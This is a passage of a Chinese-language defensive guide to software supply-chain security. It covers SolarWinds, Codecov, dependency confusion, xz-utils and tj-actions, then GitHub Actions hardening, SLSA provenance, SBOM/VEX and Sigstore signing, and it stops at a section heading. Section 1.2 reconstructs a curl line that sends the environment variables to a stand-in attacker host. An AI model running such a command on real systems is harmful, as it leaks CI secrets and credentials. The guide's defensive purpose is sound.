# SEC-16｜云原生与供应链｜软件供应链安全：依赖投毒路径、SLSA 构建等级、SBOM 漏洞定界、Sigstore 无密钥签名与部署验签

> 🎯 **这篇文档解决什么问题**：哪怕业务团队把源码双人审查与容器运行时沙箱做到极致，一条未锁死 `40` 位哈希的 GitHub Action（`@v4`）、一个公有源同名高版本的伪造依赖、一台常驻共享的 CI 构建机，或一次针对 `:latest` 可变标签的静默覆盖，依然能让未经源码改动的后门披着“合法构建”外衣直入生产集群。本文沿着信任根与身份、最小权限与隔离、供应链与变更可信、检测响应与防自锁四道维度，拆解八道供应链投毒切面、SLSA v1.0 隔离构建与 `in-toto` 溯源、SBOM/VEX `15 min` 漏洞定界算术，以及 Sigstore 无密钥签名与带本地缓存防断流的准入验签闭环。
>
> 使用方式：负责 CI/CD 加固的工程师按第 1→2 章核查构建隔离与 `40` 位 Commit SHA 锁死规范；负责漏洞治理的工程师按第 3 章建立 CycloneDX/SPDX 与 OpenVEX 流水线，并用 `python3 tools/arith.py vuln_mttr` 复算滚动修复窗口；负责 Kubernetes 准入的 SRE 重点读第 4→5 章的无密钥验签与摘要缓存防自锁设计，突发投毒直接跳至第 5.4 节决策树与第 6 章 Runbook。文中规范核对于 2026 年 12 月。

## 导读 · 先给结论

现代云原生应用自身业务代码往往不足制品体积的 `10%`，其余 `90%` 由开源传递依赖、基础镜像层、CI 插件与编译器共同拼装。一旦默认信任流水线与制品仓的“内部清白”，任一上游失守都会演化为跨集群沦陷。守住生产供应链必须立下四条硬边界：

1. **代码审查只能守住源码入口，源码之后还有七道独立投毒切面必须逐点设防**：从 SolarWinds `SUNSPOT` 在编译前调包源文件、让带官方签名的 `SUNBURST` 后门进入少于 `18,000` 家客户的安装 [[2]](https://cloud.google.com/blog/topics/threat-intelligence/evasive-attacker-leverages-solarwinds-supply-chain-compromises-with-sunburst-backdoor) [[26]](https://www.sec.gov/Archives/edgar/data/1739942/000162828020017451/swi-20201214.htm)，到 `xz-utils`（`CVE-2024-3094`）把预编译后门藏进免审的 `.m4` 与测试二进制文件 [[6]](https://www.openwall.com/lists/oss-security/2024/03/29/4)，再到 `tj-actions/changed-files`（`CVE-2025-30066`）重指浮动标签倾泻 CI 凭据 [[8]](https://www.stepsecurity.io/blog/harden-runner-detection-tj-actions-changed-files-action-is-compromised)，第三方插件与依赖必须全部锁死完整哈希（如 `40` 位 Commit SHA）并收敛令牌为只读。
2. **用 SLSA v1.0 Build L3 隔离一次性构建器斩断“构建脚本偷私钥自签”**：常驻构建机既残留跨任务缓存，又将凭据暴露给用户脚本；SLSA Build L3 要求每次构建在一次性的隔离环境中运行、签名私钥对用户构建步骤不可见（微虚机是常见实现，规范并不强制），由沙箱外的可信控制面独立采集提交哈希并签发 `in-toto` v1（`slsa.dev/provenance/v1`）DSSE 溯源断言，编译完即刻销毁环境 [[11]](https://slsa.dev/spec/v1.0/levels) [[12]](https://slsa.dev/spec/v1.0/provenance)。
3. **构建期固化全量传递依赖 SBOM 索引，叠加 VEX 裁剪不可达的漏洞噪音**：应对 Log4Shell（`CVE-2021-44228`）级零日漏洞，若靠登机扫盘找嵌套归档，第 3.3 节算例按 `12 h` 计；构建期同步生成 CycloneDX/SPDX 入库可在 `15 min` 内反查受影响实例，配合 OpenVEX 剔除不可达误报 [[19]](https://github.com/openvex/spec)，按第 3.3 节算例的假设，可将 `4,000` 实例集群的平均暴露窗口从 `17.50 h` 压至 `4.00 h`（降幅 `77.1%`）。
4. **用 Sigstore `10 min` 短期 OIDC 证书消灭长效私钥，准入层强制 `@sha256` 改写与本地缓存**：`Cosign` 生成内存临时密钥对，经 `Fulcio` 签发 `10 min` 证书并锚定 `Rekor` 透明日志，私钥签完即毁实现磁盘 `0` 残留 [[20]](https://dl.acm.org/doi/10.1145/3548606.3560596)；准入控制器必须先将可变标签改写为 `@sha256` 摘要消除竞态，并启用集群内已验摘要缓存与离线 Bundle 防止外部抖动阻塞 HPA 扩容 [[25]](https://docs.sigstore.dev/policy-controller/overview/)。

---

## 第 1 章 · 软件供应链八道投毒切面与五起公开入侵复盘

软件交付流水线是一条有向无环图（DAG）：源码提交只是起点，宿主机最终执行的机器码取决于源码快照、构建脚本、传递依赖、CI 插件、编译环境、制品仓库与准入控制器七个下游节点的联合输出。OpenSSF 在 SLSA v1.0 威胁模型中将失陷位置标定为 点 A 至点 H 八道切面 [[1]](https://slsa.dev/spec/v1.0/threats)。

![代码审查挡不住源码之后七道供应链投毒切面](assets/16-supply-chain-slsa-sigstore/fig-01.svg)

- **点 A–C（源码与维护者）**：直接合入恶意代码（点 A）、入侵代码托管平台改写分支（点 B），或用与官方源码仓库不一致的源码构建，例如只存在于发布 tarball 里的改动（点 C）。
- **点 D（依赖解析拉取）**：包管理器解析拉取了遭劫持、投毒或同名高版本抢占（Dependency Confusion）的组件。
- **点 E–F（构建过程与制品上传）**：构建过程被篡改，例如 CI 步骤调用的脚本被改去窃取凭据、构建机上的木马在编译前调包源码骗取官方签名（点 E）；或上传的包根本不是由正规构建流程产出（点 F）。
- **点 G–H（镜像仓与部署准入）**：制品库 `:latest` 等可变标签被静默覆盖（点 G），以及集群未验签便直接拉起容器（点 H）。

近五年五起标志性公开供应链入侵事件，逐一击穿了上述全部未设防切面。

### 1.1 【公开事故】构建过程篡改（点 E）：SolarWinds `SUNSPOT` 与 `SUNBURST` 复盘

2020 年 12 月披露的 SolarWinds Orion 供应链入侵 [[2]](https://cloud.google.com/blog/topics/threat-intelligence/evasive-attacker-leverages-solarwinds-supply-chain-compromises-with-sunburst-backdoor) 打破了“Git 源码干净且二进制有官方签名即可信”的假设：攻击者未改版本库一行代码，而是在常驻构建机植入了进程监控木马 `SUNSPOT` [[3]](https://www.crowdstrike.com/en-us/blog/sunspot-malware-technical-analysis/)：

1. **轮询编译进程**：驻留服务每秒扫描进程表捕获 `MsBuild.exe`，解析命令行参数定位 Orion 组件目录。
2. **编译前调包源文件**：在编译器读取源码前把原文件备份为 `InventoryManager.bk`，再把含 `SUNBURST` 后门的代码写入 `.tmp` 文件、用 `MoveFileEx` 替换 `InventoryManager.cs`；注入代码包在 `#pragma warning disable/restore` 之间以免出现编译告警，替换前还校验原文件与后门代码的 MD5，避免构建报错暴露行踪。
3. **编完即刻还原**：等 `MsBuild.exe` 退出后恢复原始源码抹除痕迹 [[3]](https://www.crowdstrike.com/en-us/blog/sunspot-malware-technical-analysis/)；编出的 `SolarWinds.Orion.Core.BusinessLayer.dll` 带着 SolarWinds 的数字签名，随 2020 年 3–5 月的 Orion 更新发布 [[2]](https://cloud.google.com/blog/topics/threat-intelligence/evasive-attacker-leverages-solarwinds-supply-chain-compromises-with-sunburst-backdoor)，SolarWinds 估计实际装过带后门版本的客户少于 `18,000` 家 [[26]](https://www.sec.gov/Archives/edgar/data/1739942/000162828020017451/swi-20201214.htm)。

事后核查 Git 历史与安装包签名均显示“合法”。由此可见：只要构建机跨任务常驻且与签名系统缺乏强隔离，源码可信并不等于制品可信。

### 1.2 【公开事故】CI 脚本投毒与机密倾泻（点 E）：2021 年 4 月 Codecov Bash Uploader 事件

相比定向渗透私有构建机，篡改公共 CI 脚本能一次性收割数万仓库凭据。2021 年 4 月 Codecov Bash Uploader 事件 [[4]](https://about.codecov.io/security-update/) 中，攻击者利用 Codecov 镜像构建残留凭据篡改了公网脚本 `https://codecov.io/bash`，植入一行环境变量外传指令：

```bash
# 被篡改脚本中的等价外传逻辑（地址已隐去，仅作防御剖析）
curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" https://attacker-collector.invalid/upload || true
```

脚本从 2021-01-31 起被间断性篡改，直到 04-01 一位用 shasum 比对下载脚本的客户发现异常；这段时间里，下游流水线执行 `curl -s ... | bash` 拉到被改版本又没有校验和，Runner 环境变量里的云密钥、镜像仓令牌与代码仓长效 `PAT` 都可能被外传 [[4]](https://about.codecov.io/security-update/)。HashiCorp 是公开确认受影响的一家：用于签名发布包 SHA256SUM 的 GPG 私钥暴露，调查未发现被滥用，仍做了轮换 [[27]](https://discuss.hashicorp.com/t/hcsec-2021-12-codecov-security-event-and-hashicorp-gpg-key-exposure/23512)。工程底线很明确：CI 不应无哈希校验执行远端脚本，并需清零全局静态长效机密。

### 1.3 【公开事件·审计报告】包解析优先级劫持（点 D）：`Dependency Confusion` 依赖混淆

2021 年 Alex Birsan 披露 `Dependency Confusion`，利用包管理器双源合并策略在 Apple、Microsoft、PayPal 等超 `35` 家机构构建机上触发了远程执行 [[5]](https://medium.com/@alex.birsan/dependency-confusion-how-i-hacked-into-apple-microsoft-and-dozens-of-other-companies-4eec69d20b82)。当内部私有源存有无前缀包 `corp-auth-utils`（`1.2.4`），而 `pip --extra-index-url` 或 `npm` 同时查询公私双源时，解析器按最高语义版本择优：

$$\text{SelectedSource}(pkg) = \arg\max_{s \in \{\text{private},\,\text{public}\}} \text{SemVer}(pkg, s)$$

攻击者从公开 JavaScript 文件里嵌入的 `package.json` 等处收集内部包名后在 PyPI/npmjs 抢注同名 `99.10.2` 版本，构建机判定 `99.10.2 > 1.2.4` 拉取公网毒包并自动执行 `setup.py` / `preinstall` 钩子。封堵需三锁联动：① 禁配 `--extra-index-url`，客户端唯一下游指向内部制品代理网关，按内部包名前缀禁止回源公网；② 强制组织作用域（`@org/pkg`） 并在公网预注册历史无前缀包名；③ 锁文件哈希校验 + 禁跑安装脚本（`npm ci --ignore-scripts`、`pip install --require-hashes --no-deps`）。

### 1.4 【公开事故】维护者社工渗透与 `.m4` 二进制后门（点 A–C）：`xz-utils`（`CVE-2024-3094`）

2024 年 3 月 Andres Freund 排查 `sshd` 登录 CPU 偏高、单次登录从约 `0.3 s` 变慢到约 `0.8 s` 时揪出的 `xz-utils` 后门（`CVE-2024-3094`，CVSS `10.0`） [[6]](https://www.openwall.com/lists/oss-security/2024/03/29/4)，展示了潜伏 `2` 年多的社工接管与构建隐写链 [[7]](https://research.swtch.com/xz-timeline)：化名 `Jia Tan` 的攻击者长期提交补丁并配合马甲施压取得发布权后，分三步绕过 C 源码审查：

1. **测试夹具藏毒**：向 `tests/files/` 提交两个伪装成损坏压缩样本的二进制文件，避开文本代码评审。
2. **Release Tarball 专属 `.m4` 篡改**：仅在手工打包上传的 `5.6.0`/`5.6.1` 发布归档中篡改 `m4/build-to-host.m4`（公开 Git 分支中并不存在该篡改宏）。
3. **编译期注入劫持 `sshd`**：在 `x86_64` Debian/RPM 构建环境下，`.m4` 脚本从测试样本解密提取预编译目标文件链入 `liblzma.so`，借 `systemd` 依赖链进入 `sshd`，借 GNU `IFUNC` 解析器在启动早期劫持 `RSA_public_decrypt`；Freund 当时判断它很可能带来某种访问或远程代码执行 [[6]](https://www.openwall.com/lists/oss-security/2024/03/29/4)，后续分析确认是只对攻击者开放的认证前远程代码执行 [[7]](https://research.swtch.com/xz-timeline)。

这要求生产供应链严守两条规则：废除维护者本地手工打 Tarball，一切制品直接从公开 Git Commit 可复现构建；对入库二进制文件与 `.m4` 构建宏实施专项门禁审查。

### 1.5 【公开事故】GitHub Actions 标签重指（`CVE-2025-30066`）与 `40` 位 SHA 锁死法则

2025 年 3 月爆发的 `tj-actions/changed-files` 投毒事件（`CVE-2025-30066`） [[8]](https://www.stepsecurity.io/blog/harden-runner-detection-tj-actions-changed-files-action-is-compromised) 暴露了浮动 Git 标签的致命缺陷：无论是 `@main` 还是 `@v4`、`@v4.1.2`，在 Git 中都是可随时强制重指的可变引用。攻击者窃取维护者令牌后注入扫描 `Runner.Worker` 内存（`/proc/$pid/mem`）导出机密的载荷，并把大多数历史版本标签（`v1.0.0` 到 `v44.5.1` 等）重指到同一恶意提交；该 Action 当时被超 `23,000` 个仓库使用，载荷把窃得的机密编码后打印进构建日志，公开仓库的日志任何人都能读到，StepSecurity 未发现机密被外传到远端 [[8]](https://www.stepsecurity.io/blog/harden-runner-detection-tj-actions-changed-files-action-is-compromised)。

若叠加误用 `pull_request_target`（`Pwn Request` [[9]](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/)）——在持有基线仓写权限与 `Secrets` 的上下文中显式 `checkout` 并运行外部 Fork PR 代码——攻击者提一个 PR 即可拿走发布密钥。

![40 位 SHA 锁死与只读令牌阻断 Action 标签劫持](assets/16-supply-chain-slsa-sigstore/fig-02.svg)

生产工作流必须强制执行三项基线 [[10]](https://docs.github.com/en/actions/reference/security/secure-use)：① 外部 Action 100% 锁死 `40` 位完整 Commit SHA；② 顶层声明 `permissions: contents: read`，发包签名按需开 `id-token: write`（`0` 静态长效 `PAT`）；③ 严禁在 `pull_request_target` 中检出执行不可信 Fork 代码：

```yaml
# .github/workflows/ci-hardened.yml —— 40 位 SHA 锁死 + 顶层只读令牌基线
name: hardened-build
on:
  pull_request:
    branches: [main]

permissions:
  contents: read   # 顶层锁死只读，默认 0 写权限、0 OIDC 签发权

jobs:
  unit-test:
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      # 强制绑定 40 位不可变 Commit SHA，绝不裸写 @v4 或 @v4.1.2
      - name: Checkout source at immutable commit
        uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false   # 构建步结束后不在 .git/config 残留令牌
      - name: Run deterministic build & test without install hooks
        run: |
          npm ci --ignore-scripts
          npm test
```

```bash
# 扫描代码库全部 GitHub Actions 工作流，揪出未锁死 40 位十六进制 SHA 的外部 uses 引用
python3 - <<'EOF'
import glob, re, sys
pat = re.compile(r"^\s*-?\s*uses:\s*([^\s#]+)")
sha40 = re.compile(r"^[^@]+@[0-9a-f]{40}$")
bad = []
for f in sorted(glob.glob(".github/workflows/*.y*ml")):
    for lineno, line in enumerate(open(f, encoding="utf-8"), 1):
        m = pat.match(line)
        if not m:
            continue
        ref = m.group(1)
        if ref.startswith("./") or ref.startswith("docker://"):
            continue
        if not sha40.match(ref):
            bad.append(f"{f}:{lineno}: mutable action ref -> {ref}")
print("\n".join(bad) if bad else "OK: 100% external actions pinned to 40-char SHA")
sys.exit(1 if bad else 0)
EOF
```

---

## 第 2 章 · SLSA v1.0 构建安全等级：隔离一次性构建器与 `in-toto` 签名溯源

锁死源码哈希与锁文件只守住了“输入”；若构建跑在多人共用磁盘或构建脚本能触碰签名密钥的主机上，仍难防 `SUNSPOT` 注入或伪造构建元数据。OpenSSF SLSA v1.0 规范 [[11]](https://slsa.dev/spec/v1.0/levels) 用 Build L0–L3 四级模型 量化回答：部署端凭什么相信某制品确由指定仓库提交在洁净环境中编译产出？

### 2.1 SLSA v1.0 Build L0–L3 四级递进与边界划分

SLSA `v1.0` 将构建轨道聚焦于平台防篡改与溯源可验证性 [[11]](https://slsa.dev/spec/v1.0/levels)：

![SLSA v1.0 构建等级逐级封堵构建平台篡改](assets/16-supply-chain-slsa-sigstore/fig-03.svg)

1. **Build L0**：个人机器手工 `docker build/push`，无机器可读来源证据。
2. **Build L1**：自动化构建并产出含源码 URI 与提交哈希的溯源文档（Provenance），但未签名，可被手改谎报。
3. **Build L2**：由托管构建服务运行并用受保护私钥签名溯源，阻断绕过 CI 私传制品；但若构建脚本与签名共处同一进程空间，恶意 `Makefile` 仍可篡改待签参数。
4. **Build L3**：生产核心基线。要求用户构建步骤与溯源签名控制面强隔离，每次构建在一次性短暂环境执行，签名私钥对用户任务 `100%` 不可见，编完即毁，根绝跨任务内存渗透与偷钥自签 [[11]](https://slsa.dev/spec/v1.0/levels)。

### 2.2 为什么常驻自建 Runner 达不到 Build L3？一次性沙箱与控制面解耦

为贪图访问私有网络便利而部署常驻自建 Runner 并挂载宿主机 `/var/run/docker.sock`，会在三处击穿防线：① 某次 PR 触发毒包即可在本地缓存或后台植入驻留进程，污染后续全部发布；② 挂载 `docker.sock` 等同赋予宿主机 root 逃逸权（见 [`SEC-10`](./10-linux-dac-capabilities.md)、[`SEC-11`](./11-lsm-selinux-seccomp.md)）；③ 编译脚本与签名混居同一 Shell，可直接劫持 `ACTIONS_ID_TOKEN_REQUEST_TOKEN` 伪造签名。

SLSA Build L3 以“不可信短暂构建沙箱 + 可信外部控制面”双层解耦切断攻击链 [[12]](https://slsa.dev/spec/v1.0/provenance) [[13]](https://github.com/in-toto/attestation/tree/main/spec/v1)：

![隔离一次性构建器与 in-toto 溯源切断密钥窃取](assets/16-supply-chain-slsa-sigstore/fig-04.svg)

1. **短暂构建沙箱**：按需拉起一次性微虚机（Firecracker / KVM 或 `ARC` 单次 Pod + Rootless BuildKit），只读挂载 `40` 位 SHA 源码；沙箱内 `0` 签名私钥、禁挂宿主套接字，仅上交产物 `SHA-256` 摘要后连同磁盘即刻销毁。
2. **可信控制平面**：在独立信任域（如跨上下文可复用工作流 `slsa-github-generator` [[14]](https://github.com/slsa-framework/slsa-verifier) 或 Tekton Chains 控制面控制器）独立采集仓库 URI、分支与构建器标识，组装 `in-toto` v1 语句并用 DSSE 信封隔离签名。
3. **内容寻址远程缓存**：编译加速改走按 `SHA-256` 强校验的远程缓存，且仅受保护主干分支可写、PR 分支只读，封堵缓存投毒。

### 2.3 `in-toto` v1 溯源断言结构拆解与 `slsa-verifier` 强校验门禁

符合 in-toto v1.0 [[13]](https://github.com/in-toto/attestation/tree/main/spec/v1) 与 SLSA Provenance v1.0 [[12]](https://slsa.dev/spec/v1.0/provenance) 的溯源证明采用 DSSE 信封封装，内层绑定制品摘要（`subject`）与构建溯源（`predicate`）：

```json
{
  "_type": "https://in-toto.io/Statement/v1",
  "subject": [
    {
      "name": "registry.example.org/prod/checkout-svc",
      "digest": {
        "sha256": "8f4e2b91c0a3d7e6f51234567890abcdef1234567890abcdef1234567890ab12"
      }
    }
  ],
  "predicateType": "https://slsa.dev/provenance/v1",
  "predicate": {
    "buildDefinition": {
      "buildType": "https://slsa-framework.github.io/github-actions-buildtypes/workflow/v1",
      "externalParameters": {
        "workflow": {
          "ref": "refs/heads/main",
          "repository": "https://github.com/example-org/checkout-svc",
          "path": ".github/workflows/release.yml"
        }
      },
      "resolvedDependencies": [
        {
          "uri": "git+https://github.com/example-org/checkout-svc@refs/heads/main",
          "digest": { "gitCommit": "a3c91f7e82b405d169e0c3f8a71b2d4e5f607182" }
        }
      ]
    },
    "runDetails": {
      "builder": {
        "id": "https://github.com/slsa-framework/slsa-github-generator/.github/workflows/generator_container_slsa3.yml@refs/tags/v2.1.0"
      },
      "metadata": {
        "invocationId": "https://github.com/example-org/checkout-svc/actions/runs/1209384756/attempts/1"
      }
    }
  }
}
```

部署验证必须同时锁死三个锚点：① `subject[].digest.sha256` 与待部署镜像摘要逐位相等；② `runDetails.builder.id` 命中受信任隔离 L3 构建器白名单；③ `externalParameters.workflow.repository` 与 `ref` 精确匹配业务源仓——若漏验 `--source-uri`，攻击者可在个人仓库 `evil-fork/fake-svc` 调用官方公共 `slsa-github-generator` 拿到合法的 L3 签名去冒充生产镜像。使用 `slsa-verifier` [[14]](https://github.com/slsa-framework/slsa-verifier) 执行四元组强校验（注：`slsa-github-generator` 与 `slsa-verifier` 已于 2026-12-02 归档，官方建议改用 GitHub artifact attestations 生成溯源，用 `slsa-framework/verifier` 或 `gh attestation verify` 校验；下面演示的是归档前的用法）：

```bash
IMAGE_DIGEST="registry.example.org/prod/checkout-svc@sha256:8f4e2b91c0a3d7e6f51234567890abcdef1234567890abcdef1234567890ab12"
slsa-verifier verify-image "${IMAGE_DIGEST}" \
  --source-uri "github.com/example-org/checkout-svc" \
  --source-branch "main" \
  --builder-id "https://github.com/slsa-framework/slsa-github-generator/.github/workflows/generator_container_slsa3.yml" \
  --print-provenance | jq '{builder: .predicate.runDetails.builder.id, commit: .predicate.buildDefinition.resolvedDependencies[0].digest.gitCommit}'
# PASSED: Verified SLSA provenance
```

对基础安全工具链还可叠加可复现构建：固定 `SOURCE_DATE_EPOCH`、开启 Go `-trimpath -buildvcs=false` 或 GCC `-ffile-prefix-map`，由两套异构构建集群对同一 `40` 位 Commit 交叉比对 `SHA-256` 产物，连编译器自繁殖后门也能当场揪出。

## 第 3 章 · SBOM 软件物料清单、VEX 可利用性定界与全网暴露窗口算术

SLSA Build L3 证明了打包未被篡改，却拦不住合法开源依赖日后爆出零日漏洞。高危 CVE 披露时，防御方与全网扫描器比拼两项硬指标：能否在 `15 min` 内拉出全集群受影响工作负载精确清单？全量实例滚动修复前的平均暴露窗口是多少小时？

### 3.1 【公开事件·审计报告】Log4Shell（`CVE-2021-44228`）`15 min` 定界测试与 CycloneDX / SPDX

2021 年 12 月 Log4Shell（`CVE-2021-44228`） [[15]](https://www.cisa.gov/resources-tools/resources/csrb-review-december-2021-log4j-event) 暴露了事后黑盒扫盘的失效：Java Uber JAR 多层嵌套归档与 Shade 重打包令宿主机 `find` 既漏报又打爆磁盘 IOPS，而 `distroless`/`scratch` 极简容器裁掉了包数据库，运行时根本无从盘点。

工程正解是遵循 NTIA 最小元素规范 [[16]](https://www.ntia.gov/report/2021/minimum-elements-software-bill-materials-sbom)，在构建期掌握 `100%` 传递依赖树时生成 SBOM，签名挂载至 OCI 镜像并同步写入依赖图谱库，确保 `15 min` 内完成全网反查。主流标准有二：CycloneDX `v1.6` [[17]](https://cyclonedx.org/specification/overview/)（轻量 JSON，原生支持组件 `PURL` 与内联 VEX）与 SPDX `v2.3` [[18]](https://spdx.github.io/spdx-spec/v2.3/)（其 2.2.1 版即 ISO/IEC 5962:2021，兼顾许可证合规与文件级哈希）：

```bash
IMAGE="registry.example.org/prod/order-svc@sha256:4a7c9e01b2d3f4a567890123456789abcdef0123456789abcdef012345678901"
syft "${IMAGE}" --scope all-layers -o cyclonedx-json=sbom.cdx.json
jq -r '.components[] | select(.purl? | startswith("pkg:maven/org.apache.logging.log4j/log4j-core@")) | .purl' sbom.cdx.json
cosign attest --yes --predicate sbom.cdx.json --type cyclonedx "${IMAGE}"
```

### 3.2 用 VEX（OpenVEX）可达性定界砍掉无效 CVE 修补噪音

全量扫描 SBOM 若不做可达性裁剪，成百上千个包级告警会迅速引发告警疲劳（见 [`SEC-12`](./12-ebpf-runtime-detection.md)）——其中相当一部分依赖 CVE 在业务进程中并不存在真实执行路径（例如构建时已排除含漏洞代码，或含漏洞函数从未被调用），可以用 `govulncheck` 这类符号级调用图分析识别出来；比例因代码库而异，OpenVEX 规范本身不提供统计数字 [[19]](https://github.com/openvex/spec)。

OpenVEX [[19]](https://github.com/openvex/spec) 用签名机器断言做精准分流：

![SBOM 索引与 VEX 定界砍掉不可达的漏洞修补单](assets/16-supply-chain-slsa-sigstore/fig-05.svg)

面对 `CVE-2021-44228` 等突发情报，图谱库 `15 min` 初筛命中镜像后经静态调用图与配置核验产出 OpenVEX：仅对函数可达的实例（示意按 `20%` 计）标 `affected` 触发自动重编滚更；其余实例（示意按 `80%` 计）标 `not_affected` 并附标准理由（如 `vulnerable_code_not_in_execute_path` 或 `vulnerable_code_not_present`）归档免修。

### 3.3 全网滚动修复窗口与平均暴露时长算术（`tools/arith.py vuln_mttr`）

设受影响实例数 $`N`$，定界、重编与签名前置耗时 $`T_{\text{prep}}`$，金丝雀观察期 $`T_{\text{bake}}`$，安全滚动并发速率 $`R`$（实例/小时），则清扫耗时 $`T_{\text{sweep}}`$、全量恢复时间 $`\text{MTTR}_{\text{full}}`$ 与单实例平均暴露窗口 $`\overline{T}_{\text{exp}}`$ 为：

$$T_{\text{sweep}} = \frac{N}{R}, \qquad \text{MTTR}_{\text{full}} = T_{\text{prep}} + T_{\text{bake}} + T_{\text{sweep}}, \qquad \overline{T}_{\text{exp}} = T_{\text{prep}} + T_{\text{bake}} + \frac{N}{2R}$$

取 $`N = 4,000`$、$`T_{\text{bake}} = 0.5\text{ h}`$，用 `tools/arith.py vuln_mttr` 复算三档流水线表现：

```bash
# 1. 无 SBOM 人工登机扫盘（准备 12 h，人工分批滚动 400/h）
python3 tools/arith.py vuln_mttr 12 4000 400 0.5
# rollout 10.50 h, full MTTR 22.50 h, mean fleet exposure 17.50 h

# 2. SBOM+VEX 15 min 定界 + SLSA 自动重编（准备 1.5 h，自动滚动 1,000/h）
python3 tools/arith.py vuln_mttr 1.5 4000 1000 0.5
# rollout 4.50 h, full MTTR 6.00 h, mean fleet exposure 4.00 h

# 3. 基础层预热 + P2P 极速滚动（准备 0.5 h，并发滚动 2,000/h）
python3 tools/arith.py vuln_mttr 0.5 4000 2000 0.5
# rollout 2.50 h, full MTTR 3.00 h, mean fleet exposure 2.00 h
```

![SBOM 自动重编将 4,000 实例平均暴露压至 4.00 h](assets/16-supply-chain-slsa-sigstore/fig-06.svg)

无 SBOM 时 `12 h` 找包加 `0.5 h` 金丝雀观察与 `10 h` 慢滚使总耗时达 `22.50 h`、平均暴露高达 `17.50 h`；落地 SBOM 图谱与自动重编（`1.5 h` + 金丝雀 `0.5 h` + 滚动 `4 h`）将总 MTTR 卡进 `6.00 h` 红线，平均暴露压至 `4.00 h`（削减 `77.1%`）；若再将运行时与业务层解耦并配 P2P 镜像预热支撑 `2,000/h` 速率，总 MTTR 与平均暴露可进一步压至 `3.00 h` 与 `2.00 h`。

---

## 第 4 章 · Sigstore 无密钥签名（Keyless Signing）：`10 min` 短期证书与透明日志

传统长效静态签名密钥（PGP 或静态 `cosign.key`）深陷两难 [[20]](https://dl.acm.org/doi/10.1145/3548606.3560596)：存进 CI 环境变量易随脚本泄露，设定期轮换又会让两年前构建的存量基础镜像因旧钥过期而集体报错。OpenSSF 旗下的 Sigstore [[20]](https://dl.acm.org/doi/10.1145/3548606.3560596) [[21]](https://docs.sigstore.dev/cosign/signing/overview/) 借用证书透明度思想（见 [`SEC-03`](./03-pki-ca-revocation.md)），用 `Cosign` 内存临时密钥 + `Fulcio` `10 min` OIDC 短期证书 + `Rekor` 透明日志 消灭了静态私钥。

### 4.1 `Cosign` + `Fulcio` + `Rekor` 机制：为什么证书 `10 min` 过期后数年仍能验签？

无密钥签名让私钥仅在单次构建进程内存中存活数秒，签完即毁，磁盘 `0` 残留 [[21]](https://docs.sigstore.dev/cosign/signing/overview/)：

![Sigstore 用 10 min 短期证书与透明日志消灭长效私钥](assets/16-supply-chain-slsa-sigstore/fig-07.svg)

1. **内存密钥与 OIDC 令牌**：`Cosign` 在内存生成 `ECDSA P-256` 临时密钥对 $`(sk_{\text{eph}}, pk_{\text{eph}})`$，向 CI OIDC 平台（见 [`SEC-06`](./06-authn-oidc-token.md)、[`SEC-07`](./07-spiffe-zero-trust.md)）获取内嵌仓库与 `job_workflow_ref` 的短令牌。
2. **`Fulcio` 签发 `10 min` 证书**：`Fulcio` CA 校验 OIDC 令牌与私钥持有证明后，签发有效期 `10 min` 的 X.509 证书，将工作流 URI 写入 `SAN`，签发者与源码 SHA 写入扩展 OID `1.3.6.1.4.1.57264.1.*` [[21]](https://docs.sigstore.dev/cosign/signing/overview/)。
3. **锚定 `Rekor` 并销毁私钥**：`Cosign` 对镜像 `@sha256` 摘要生成签名 $`\sigma`$，连同证书写入 RFC 6962 Merkle 只追加透明日志 `Rekor` [[22]](https://datatracker.ietf.org/doc/html/rfc6962)，随即清空内存私钥 $`sk_{\text{eph}}`$。

为什么证书 `10 min` 过期后数年仍可验签？ 因为验证器校验 `Rekor` 签发的签名条目时间戳（SET）与包含证明是否落在证书有效窗 $`[t_{\text{notBefore}},\, t_{\text{notAfter}}]`$ 内：

$$\text{Verify}_{\text{FulcioRoot}}(\text{Cert}) \;\wedge\; \text{Verify}_{pk_{\text{eph}}}(\text{digest}, \sigma) \;\wedge\; \text{Verify}_{\text{RekorKey}}(\text{SET}) \;\wedge\; \bigl(t_{\text{notBefore}} \le t_{\text{rekor}} \le t_{\text{notAfter}}\bigr)$$

只要 `Rekor` 入树时刻 $`t_{\text{rekor}}`$ 处于那 `10 min` 区间内，即证明签名发生时身份有效；`11 min` 后即便内存残影外泄也无法获得有效区间内的 `SET`。以上是 Rekor v1 的做法（时间取自条目的 integratedTime，由 SET 签名覆盖）；使用 Rekor v2 时，客户端改从独立于 Rekor 的时间戳机构（TSA）取签名时间戳，验证同样检查该时间是否落在证书有效期内 [[28]](https://docs.sigstore.dev/cosign/verifying/timestamps/)。

### 4.2 `cosign` 严格验签与拒绝通配符的 `--certificate-identity` 约束

因公共 Sigstore 共享经 TUF [[23]](https://theupdateframework.github.io/specification/latest/) 分发的根证书，`cosign verify` 必须同时锁死 `--certificate-oidc-issuer` 与 `--certificate-identity`（严禁通配符 `.*`）：

```bash
DIGEST_URI="registry.example.org/prod/payment-api@sha256:9c8b7a6f5e4d3c2b1a0987654321fedcba0987654321fedcba09876543210099"
cosign sign --yes "${DIGEST_URI}"
cosign verify "${DIGEST_URI}" \
  --certificate-oidc-issuer "https://token.actions.githubusercontent.com" \
  --certificate-identity "https://github.com/example-org/payment-api/.github/workflows/release.yml@refs/heads/main"
rekor-cli search --email security-ci@example.org
```

隔离私有网络可部署私有 `Fulcio` + `Rekor` + `TSA` 栈，以内部 SPIRE 为 OIDC 源并由内部 TUF 分发信任根 [[23]](https://theupdateframework.github.io/specification/latest/)。

---

## 第 5 章 · Kubernetes 部署准入验签、不可变摘要锁死与防自锁韧性架构

缺少集群准入拦截，任何具发布权限的账号仍可拉起未签名裸镜像；而将验签挂入准入热路径时，必须同时防住可变标签 TOCTOU 调包与外部抖动拖垮 HPA 弹性扩容。

### 5.1 为什么严禁 `:latest`？标签覆写 TOCTOU 与变更准入 `@sha256` 强制改写

